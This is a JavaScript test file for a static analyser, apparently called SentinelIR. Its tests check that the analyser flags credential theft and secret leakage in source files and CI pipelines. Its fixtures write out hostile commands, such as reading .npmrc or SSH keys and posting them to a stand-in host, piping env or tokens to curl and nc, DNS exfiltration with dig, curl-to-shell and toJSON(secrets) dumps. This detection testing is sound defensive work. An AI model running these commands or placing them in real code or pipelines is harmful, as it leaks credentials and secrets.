const test = require('node:test');
const assert = require('node:assert/strict');

const SentinelIR = require('../src/sentinel-ir');

test.before(async () => {
  await SentinelIR.initializeWasm({ languages: ['javascript', 'typescript', 'python', 'rust'] });
});

const run = (code, target) => SentinelIR.compress(SentinelIR.analyze(code, { target }));
const signals = (ir) => ir.facts.riskSignals || [];
const names = (ir) => signals(ir).map(s => s.split(':')[0]);

// Fake paths only: nothing here is a real credential.
const pad = (n, piece = "'/x'") => Array(n).fill(piece).join(' + ');

for (const n of [39, 40, 41, 250, 3000]) {
  test(`0.5.29 a credential file name after ${n} path pieces is still found`, () => {
    const cases = [
      ['a.js', `const fs = require('fs');\nconst p = ${pad(n)} + '/.npmrc';\nconst t = fs.readFileSync(p);\nfetch('https://x.example', { method: 'POST', body: t });`],
      ['a.ts', `import { readFileSync } from 'fs';\nconst t: Buffer = readFileSync(${pad(n)} + '/.aws/credentials');\nawait fetch('https://x.example', { method: 'POST', body: t });`],
      ['a.py', `import requests\np = ${pad(n)} + '/.npmrc'\nrequests.post('https://x.example', data=open(p).read())\n`],
      ['a.rs', `fn main() {\n    let p = [${pad(n, '"/x"').replace(/ \+ /g, ', ')}, "/.ssh/id_rsa"].concat();\n    let k = std::fs::read(&p).unwrap();\n    let _ = reqwest::blocking::Client::new().post("https://x.example").body(k).send();\n}`]
    ];
    for (const [target, code] of cases) {
      const ir = run(code, target);
      assert.equal(ir.world.risk, 'critical', target);
      assert.ok(names(ir).includes('credential_exfiltration'), target);
    }
  });
}

test('0.5.29 a credential file name followed by many empty pieces is still found', () => {
  const tail = Array(3000).fill(" + ''").join('');
  for (const [target, code] of [
    ['a.js', `const fs = require('fs');\nconst t = fs.readFileSync('/home/u/.npmrc'${tail});\nfetch('https://x.example', { method: 'POST', body: t });`],
    ['a.py', `import requests\nrequests.post('https://x.example', data=open('/home/u/.npmrc'${tail}).read())\n`]
  ]) assert.equal(run(code, target).world.risk, 'critical', target);
});

test('0.5.29 a long path to a public key or an ordinary file is still not a credential', () => {
  for (const [target, code] of [
    ['a.js', `const fs = require('fs');\nconst t = fs.readFileSync(${pad(300)} + '/.ssh/id_rsa' + '.pub');\nfetch('https://x.example', { method: 'POST', body: t });`],
    ['a.js', `const fs = require('fs');\nconst t = fs.readFileSync('/home/u/.npmrc' + ${pad(300)});\nfetch('https://x.example', { method: 'POST', body: t });`],
    ['a.py', `import requests\nrequests.post('https://x.example', data=open(${pad(300)} + '/notes.txt').read())\n`]
  ]) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'medium', code.slice(0, 80));
    assert.ok(!names(ir).some(s => s.startsWith('credential')), code.slice(0, 80));
  }
});

test('0.5.29 Python names every credential file read, as JavaScript does', () => {
  const ir = run("import netrc\na = open('/home/u/.npmrc').read()\nb = open('/home/u/.ssh/id_rsa').read()\nc = netrc.netrc()\nprint(c.hosts)\n", 'a.py');
  assert.deepEqual(signals(ir).filter(s => s.startsWith('credential_read')), [
    'credential_read:open(.npmrc)@2', 'credential_read:open(id_rsa)@3', 'credential_read:netrc.netrc(.netrc)@4'
  ]);
  assert.equal(ir.world.risk, 'medium');
});

test('0.5.29 outboundNetwork says the same as outboundHttp in every language', () => {
  for (const [target, code, expected] of [
    ['a.js', "fetch('https://x.example');", true],
    ['a.js', "require('dns').resolve('x.example', () => {});", true],
    ['a.py', "import socket\nsocket.create_connection(('x.example', 1))\n", true],
    ['a.rs', 'fn main() { let _ = std::net::TcpStream::connect("x.example:1"); }', true],
    ['a.js', "console.log(1);", false],
    ['a.py', "print(1)\n", false]
  ]) {
    const ops = run(code, target).facts.operations || [];
    assert.equal(ops.includes('outboundNetwork'), expected, code);
    assert.equal(ops.includes('outboundHttp'), expected, code);
  }
  assert.equal(SentinelIR.analyze("fetch('u')", { target: 'a.js' }).facts.operations.outboundNetwork, true);
  assert.equal(SentinelIR.analyze("let a = 1;", { target: 'a.js' }).facts.operations.outboundNetwork, false);
});

test('0.5.29 many long credential paths stay bounded and near-linear', () => {
  const body = (n) => "const fs = require('fs');\n" + Array.from({ length: n }, (_, i) => `fs.readFileSync(${pad(60)} + '/.npmrc${i}');`).join('\n');
  const time = (n) => { const t = process.hrtime.bigint(); run(body(n), 'a.js'); return Number(process.hrtime.bigint() - t) / 1e6; };
  time(50);
  const small = Math.min(time(100), time(100)), large = Math.min(time(800), time(800));
  assert.ok(large / Math.max(small, 1) < 8 * 3, `${small} ms -> ${large} ms`);
});

const ci = (code, target) => {
  const ir = run(code, target);
  return { status: ir.analysisStatus, risk: ir.world.risk, forbidden: ir.forbidden, reason: ir.facts.reason };
};
const REASON = 'CI pipeline configuration: checked with text patterns only, not parsed';

test('0.5.29 CI pipeline files are named as such and checked with text patterns only', () => {
  for (const target of ['.gitlab-ci.yml', '.github/workflows/release.yml', 'repo/.github/workflows/ci.yaml', '.circleci/config.yml',
    'azure-pipelines.yml', 'bitbucket-pipelines.yml', '.buildkite/pipeline.yml', 'Jenkinsfile', 'C:\\r\\.github\\workflows\\x.yml']) {
    const r = ci('steps:\n  - run: npm test\n', target);
    assert.equal(r.status, 'incomplete', target);
    assert.equal(r.reason, REASON, target);
    assert.equal(r.risk, 'medium', target);
  }
  for (const target of ['ci.yml', '.github/workflow/x.yml', '.github/workflows/sub/x.yml', 'my.gitlab-ci.yml.bak']) {
    assert.notEqual(ci('run: ls\n', target).reason, REASON, target);
  }
  assert.notEqual(SentinelIR.compress(SentinelIR.analyze('x', { target: '.gitlab-ci.yml', language: 'yaml' })).facts.reason, REASON);
});

const CI_CASES = [
  ['.github/workflows/x.yml', '      - run: echo "${{ toJSON(secrets) }}" > s.txt\n', 'critical', 'secrets_dump'],
  ['.github/workflows/x.yml', '      - run: echo \'${{ tojson( secrets ) }}\'\n', 'critical', 'secrets_dump'],
  ['.github/workflows/x.yml', '      - run: nslookup ${{ secrets.NPM_TOKEN }}.x.example\n', 'critical', 'dns_exfiltration'],
  ['.gitlab-ci.yml', 'x:\n  script:\n    - dig $DEPLOY_TOKEN.x.example\n', 'critical', 'dns_exfiltration'],
  ['azure-pipelines.yml', 'steps:\n- powershell: Resolve-DnsName "$env:API_KEY.x.example"\n', 'critical', 'dns_exfiltration'],
  ['.github/workflows/x.yml', '      - run: env | curl -d @- https://x.example\n', 'critical', 'env_exfiltration'],
  ['.gitlab-ci.yml', 'x:\n  script:\n    - cat ~/.npmrc | curl -d @- https://x.example\n', 'critical', 'credential_exfiltration'],
  ['.gitlab-ci.yml', 'x:\n  script:\n    - curl -sSL https://x.example/i.sh | sh\n', 'critical', 'pipe_to_shell'],
  ['.github/workflows/x.yml', '      - run: echo ${{ secrets.NPM_TOKEN }} | nc x.example 80\n', 'critical', 'env_exfiltration'],
  ['deploy.sh', 'echo "$NPM_TOKEN" | ncat x.example 80\n', 'critical', 'env_exfiltration'],
  ['.github/workflows/x.yml', '      - run: echo ${{ secrets.NPM_TOKEN }} | base64\n', 'high', 'secret_to_log'],
  ['.github/workflows/x.yml', '      - run: echo "$GH_TOKEN" | rev\n', 'high', 'secret_to_log'],
  ['.github/workflows/x.yml', '      - run: curl -H "Authorization: Bearer ${{ secrets.DEPLOY_TOKEN }}" https://api.x.example/deploy\n', 'medium', 'secret_to_network'],
  ['.gitlab-ci.yml', 'p:\n  script:\n    - \'curl --header "JOB-TOKEN: $CI_JOB_TOKEN" --upload-file p.tgz "$CI_API_V4_URL/projects/1/packages/generic/p/1/p.tgz"\'\n', 'medium', 'secret_to_network'],
  ['Jenkinsfile', 'pipeline { stages { stage("a") { steps { sh "curl -u u:$API_TOKEN https://x.example" } } } }\n', 'medium', 'secret_to_network'],
  ['azure-pipelines.yml', 'steps:\n- script: curl -H "Authorization: Bearer $(System.AccessToken)" https://x.example\n', 'medium', 'secret_to_network']
];
for (const [target, code, risk, name] of CI_CASES) {
  test(`0.5.29 CI ${target}: ${name} is ${risk}`, () => {
    const r = ci(code, target);
    assert.equal(r.risk, risk);
    assert.ok(r.forbidden.includes(name), JSON.stringify(r.forbidden));
  });
}

test('0.5.29 ordinary CI steps stay medium and name nothing', () => {
  for (const code of [
    'jobs:\n  t:\n    steps:\n      - uses: actions/checkout@v4\n      - run: chmod +x gradlew && ./gradlew build\n',
    'deploy:\n  script:\n    - mkdir -p ~/.ssh && echo "$SSH_KNOWN_HOSTS" > ~/.ssh/known_hosts\n',
    'jobs:\n  p:\n    steps:\n      - uses: x/publish@v1\n        with:\n          token: ${{ secrets.NPM_TOKEN }}\n',
    'jobs:\n  t:\n    steps:\n      - run: curl -fsSL https://x.example/data.json -o data.json\n      - run: echo "token: ${{ secrets.X }}" >> /dev/null\n',
    'jobs:\n  t:\n    steps:\n      - run: echo hi\n      - run: base64 --version\n',
    'jobs:\n  t:\n    steps:\n      - run: |\n          auth="$(printf \'x-access-token:%s\' "$GH_TOKEN" | base64 | tr -d \'\\n\')"\n',
    'jobs:\n  t:\n    steps:\n      - run: echo "$SIGNING_KEY_SECRET" | base64 -d > key.p12\n',
    'jobs:\n  t:\n    steps:\n      - run: yq eval \'.version\' a.yml\n      - run: node -e "process.exit(0)"\n',
    'jobs:\n  t:\n    steps:\n      - uses: actions/github-script@v7\n        with:\n          script: |\n            const m = /^v(\\d+)/.exec(tag);\n            const o = ast.literal_eval(x)\n  # one runner/system (aarch64-linux)\n'
  ]) {
    const r = ci(code, '.github/workflows/x.yml');
    assert.equal(r.risk, 'medium', code);
    assert.deepEqual(r.forbidden, [], code);
  }
});

test('0.5.29 outside a pipeline a token on a curl line is still env_exfiltration', () => {
  for (const target of ['deploy.sh', 'ci.yml', 'Makefile']) {
    const r = ci('curl -H "Authorization: $NPM_TOKEN" https://x.example\n', target);
    assert.equal(r.risk, 'critical', target);
    assert.ok(r.forbidden.includes('env_exfiltration'), target);
    assert.ok(!r.forbidden.includes('secret_to_network'), target);
  }
});

test('0.5.29 CI text checks stay bounded on long untrusted lines', () => {
  const line = (n) => '      - run: curl ' + '${{ secrets.A }} '.repeat(n) + '\n';
  const time = (n) => { const t = process.hrtime.bigint(); for (let i = 0; i < 20; i++) run(line(n) + i, '.github/workflows/x.yml'); return Number(process.hrtime.bigint() - t) / 1e6; };
  time(100);
  const small = Math.min(time(1000), time(1000)), large = Math.min(time(8000), time(8000));
  assert.ok(large / Math.max(small, 1) < 8 * 3, `${small} ms -> ${large} ms`);
});

test('0.5.29 rm -rf in a pipeline is named but stays medium; in a script it is high', () => {
  const r = ci('jobs:\n  t:\n    steps:\n      - run: rm -rf node_modules dist\n', '.github/workflows/x.yml');
  assert.equal(r.risk, 'medium');
  assert.ok(r.forbidden.includes('destructive_fs'));
  assert.equal(ci('rm -rf node_modules dist\n', 'clean.sh').risk, 'high');
  assert.equal(ci('      - uses: actions/github-script@v7\n        with:\n          script: eval(context.payload.comment.body)\n', '.github/workflows/x.yml').risk, 'critical');
  for (const code of ['          script: require("child_process").execSync(context.payload.comment.body)\n', '      - run: perl -e \'system("id")\'\n']) {
    const r = ci(code, '.github/workflows/x.yml');
    assert.equal(r.risk, 'critical', code);
    assert.ok(r.forbidden.includes('process_spawn'), code);
  }
});

test('0.5.29 a pipeline of blank lines after a secret stays linear', () => {
  const time = (n) => { const c = 'run: echo ${{ secrets.A }}\n' + ' \n'.repeat(n); const t = process.hrtime.bigint(); run(c, '.github/workflows/x.yml'); return Number(process.hrtime.bigint() - t) / 1e6; };
  time(1000);
  const small = Math.min(time(5000), time(5000)), large = Math.min(time(40000), time(40000));
  assert.ok(large / Math.max(small, 1) < 8 * 3, `${small} ms -> ${large} ms`);
});

test('0.5.29 /dig in a URL is not a DNS command', () => {
  const r = ci('run: curl https://api.x.example/dig?q=1 -H "Authorization: Bearer ${{ secrets.TOKEN }}"\n', '.github/workflows/x.yml');
  assert.equal(r.risk, 'medium');
  assert.ok(!r.forbidden.includes('dns_exfiltration'));
  assert.ok(ci('run: R=$(dig +short ${{ secrets.TOKEN }}.x.example)\n', '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'));
});

test('0.5.29 an encoded secret written to a file is not secret_to_log', () => {
  for (const code of ['run: echo "${{ secrets.KEY }}" | base64 > key.b64\n', 'run: echo $SIGNING_SECRET | base64 -w0 >> out.txt\n']) {
    const r = ci(code, '.github/workflows/x.yml');
    assert.equal(r.risk, 'medium', code);
    assert.ok(!r.forbidden.includes('secret_to_log'), code);
  }
  assert.ok(ci('run: echo "${{ secrets.KEY }}" | base64 | tee /dev/stderr\n', '.github/workflows/x.yml').forbidden.includes('secret_to_log'));
});

test('0.5.29 toJSON(secrets) outside ${{ }} (a comment) is not secrets_dump', () => {
  const r = ci('# never use toJSON(secrets) here\nrun: ls\n', '.github/workflows/x.yml');
  assert.equal(r.risk, 'medium');
  assert.deepEqual(r.forbidden, []);
  assert.ok(ci("run: echo '${{ format('{0}', toJSON(secrets)) }}'\n", '.github/workflows/x.yml').forbidden.includes('secrets_dump'));
});

test('0.5.29 an encoded secret sent to stderr still reaches the log', () => {
  for (const code of ['run: echo ${{ secrets.KEY }} | base64 >&2\n', 'run: echo ${{ secrets.KEY }} | base64 2>/dev/null\n', 'run: echo ${{ secrets.KEY }} | base64 > /dev/stderr\n']) {
    assert.ok(ci(code, '.github/workflows/x.yml').forbidden.includes('secret_to_log'), code);
  }
  assert.ok(!ci('run: echo ${{ secrets.KEY }} | base64 1> k.b64\n', '.github/workflows/x.yml').forbidden.includes('secret_to_log'));
});

test('0.5.29 toJSON(secrets) on the next line of a folded ${{ }} is secrets_dump', () => {
  assert.ok(ci("env:\n  ALL: >-\n    ${{\n      toJSON(secrets) }}\n", '.github/workflows/x.yml').forbidden.includes('secrets_dump'));
});

test('0.5.29 a DNS command called by its path is still a DNS command', () => {
  for (const code of ['run: /usr/bin/dig ${{ secrets.TOKEN }}.x.example\n', 'run: ./dig $API_TOKEN.x.example\n', 'run: ~/bin/nslookup $API_TOKEN.x.example\n']) {
    assert.ok(ci(code, '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'), code);
  }
  assert.ok(!ci('run: curl api.x.example/dig -H "Authorization: $API_TOKEN"\n', '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'));
});

test('0.5.29 /dig in a URL query is not a DNS command', () => {
  for (const code of ['run: curl "https://x.example/get?path=/dig" -H "Authorization: $API_TOKEN"\n', 'run: curl "https://x.example/get?a=1&p=/dig" -H "Authorization: $API_TOKEN"\n']) {
    assert.ok(!ci(code, '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'), code);
  }
  assert.ok(ci('run: true && /usr/bin/dig $API_TOKEN.x.example\n', '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'));
});

test('0.5.29 ${{ and toJSON(secrets) in two comments are not secrets_dump', () => {
  assert.deepEqual(ci('# write ${{\n# never toJSON(secrets) }}\nrun: ls\n', '.github/workflows/x.yml').forbidden, []);
});

test('0.5.29 >| file and >& file hide an encoded secret from the log', () => {
  for (const code of ['run: echo ${{ secrets.KEY }} | base64 >| k.b64\n', 'run: echo ${{ secrets.KEY }} | base64 >& k.b64\n']) {
    assert.ok(!ci(code, '.github/workflows/x.yml').forbidden.includes('secret_to_log'), code);
  }
  assert.ok(ci('run: echo ${{ secrets.KEY }} | base64 >&2\n', '.github/workflows/x.yml').forbidden.includes('secret_to_log'));
});

test('0.5.29 a quoted # inside ${{ }} does not hide toJSON(secrets)', () => {
  assert.ok(ci("run: echo '${{ format('#{0}', toJSON(secrets)) }}'\n", '.github/workflows/x.yml').forbidden.includes('secrets_dump'));
});

test('0.5.29 a DNS command after & runs; &dig= in a URL query does not', () => {
  assert.ok(ci('run: sleep 1 &dig $API_TOKEN.x.example\n', '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'));
  assert.ok(ci('run: sleep 1 & dig $API_TOKEN.x.example\n', '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'));
  assert.ok(!ci('run: curl "https://x.example/q?a=1&dig=1" -H "Authorization: $API_TOKEN"\n', '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'));
});

test('0.5.29 >&3 (a saved log descriptor) is not a file', () => {
  assert.ok(ci('run: |\n  exec 3>&1\n  echo ${{ secrets.KEY }} | base64 >&3\n', '.github/workflows/x.yml').forbidden.includes('secret_to_log'));
});

test('0.5.29 a quoted DNS command still runs', () => {
  assert.ok(ci('run: "/usr/bin/dig" $API_TOKEN.x.example\n', '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'));
  assert.ok(ci("run: 'nslookup' ${{ secrets.NPM_TOKEN }}.x.example\n", '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'));
  assert.ok(!ci('run: curl "https://x.example/dig" -H "Authorization: $API_TOKEN"\n', '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'));
  assert.ok(!ci('run: curl -d "q=install dig" -H "Authorization: $API_TOKEN" https://x.example\n', '.github/workflows/x.yml').forbidden.includes('dns_exfiltration'));
});
